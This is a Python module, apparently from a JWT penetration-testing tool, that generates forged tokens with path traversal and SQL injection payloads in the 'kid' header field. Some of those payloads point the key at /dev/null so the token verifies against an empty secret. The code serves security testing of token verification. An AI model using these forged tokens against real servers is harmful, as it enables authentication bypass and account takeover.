"""
kid_injection.py — tests whether the JWT header's "kid" (Key ID) field is
unsafely used server-side to locate the verification key.

Real-world pattern this targets: some implementations take the "kid"
value straight from the attacker-controlled token header and plug it into
a file path (`open(f"keys/{kid}.pem")`) or a database query
(`SELECT key FROM keys WHERE id = '{kid}'`) with no sanitization — making
"kid" a path traversal or SQL injection vector, and in the worst case
(path traversal to e.g. /dev/null or an attacker-writable file) a way to
control what key the server verifies against entirely.

This module only BUILDS the candidate forged tokens — actually sending
them against a live endpoint and checking the response is the caller's
job (same pattern as none_alg.py), since what counts as a successful
injection depends entirely on the target's behavior.
"""

from core.encoder import encode_hs256

PATH_TRAVERSAL_PAYLOADS = [
    "../../../../dev/null",
    "../../../../../../../../dev/null",
    "/dev/null",
]

SQLI_PAYLOADS = [
    "' OR '1'='1",
    "x' UNION SELECT 'attacker_known_key' -- ",
    "nonexistent' OR 1=1 -- ",
]


def generate_candidates(original_header: dict, payload: dict, forged_secret: str = "") -> list:
    """
    Returns (description, forged_token) pairs, one per kid payload. Each
    token is signed with `forged_secret` (empty string by default — the
    classic path-traversal-to-/dev/null trick effectively makes the
    verification key empty bytes, so that's a sensible default to pair
    with the path traversal payloads specifically).
    """
    candidates = []
    for p in PATH_TRAVERSAL_PAYLOADS:
        header = dict(original_header, kid=p)
        token = encode_hs256(header, payload, forged_secret)
        candidates.append((f"path traversal kid={p!r} (signed with empty secret)", token))

    for p in SQLI_PAYLOADS:
        header = dict(original_header, kid=p)
        token = encode_hs256(header, payload, forged_secret)
        candidates.append((f"SQLi kid={p!r}", token))

    return candidates
